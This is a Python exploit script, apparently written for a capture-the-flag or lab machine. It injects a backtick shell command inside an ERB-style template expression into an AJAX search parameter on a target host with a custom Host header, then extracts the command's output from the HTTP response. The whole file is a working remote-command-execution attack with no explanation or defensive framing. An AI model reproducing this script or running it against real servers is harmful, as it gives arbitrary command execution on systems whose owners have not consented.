#!/usr/bin/env python3
import sys, html, urllib.request, urllib.parse
IP = sys.argv[1] if len(sys.argv) > 1 else "10.10.97.62"
cmd = sys.argv[-1]
bt = "%60"
payload = "%3C%25%3D" + bt + urllib.parse.quote(cmd, safe="") + bt + "%25%3E"
url = f"http://{IP}/ajax?s=" + payload
req = urllib.request.Request(url, headers={"Host": "panel.broodmother.ulfr"})
try:
    body = urllib.request.urlopen(req, timeout=30).read().decode(errors="replace")
except Exception as e:
    print("ERR:", e); sys.exit(1)
m = body.split("No results found for ", 1)
out = html.unescape(m[1].replace("</p>", "")) if len(m) > 1 else body
print(out)
